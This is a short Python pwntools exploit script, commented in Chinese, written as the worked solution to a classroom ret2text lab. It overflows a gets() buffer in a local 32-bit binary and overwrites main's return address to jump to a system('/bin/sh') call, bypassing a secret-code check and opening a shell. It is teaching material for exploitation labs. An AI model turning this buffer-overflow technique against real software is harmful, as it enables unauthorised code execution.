#!/usr/bin/env python3
# 实验 2A 课堂例题 ret2text 的 exp
#
# 思路：gets(s) 溢出，覆盖 main() 的返回地址，
#       让 main() 返回时直接跳到 secure() 里 system("/bin/sh") 的调用指令，
#       从而绕过 "input == secretcode" 的判断。
#
# 运行：python exp.py   （需要 pwntools，在与二进制相同的目录下）
from pwn import *

context.arch = 'i386'
context.log_level = 'info'

# secure() 中 "push "/bin/sh" ; call system" 的地址，
# 即 cmp / jne 之后的第一条指令（objdump -d -M intel ret2text，见 ../analyze.sh）
system_sh_addr = 0x08049215
# 缓冲区 s 首地址到返回地址的距离：s 位于 [ebp-0x64]，再加 4 字节保存的 ebp
# （gdb 在 call gets 处断下，用 $ebp - $eax 验证得到 0x64）
offset = 0x64 + 4

sh = process('./ret2text')
sh.recvuntil(b'do you know anything?')

payload = b'A' * offset + p32(system_sh_addr)
sh.sendline(payload)
sh.interactive()
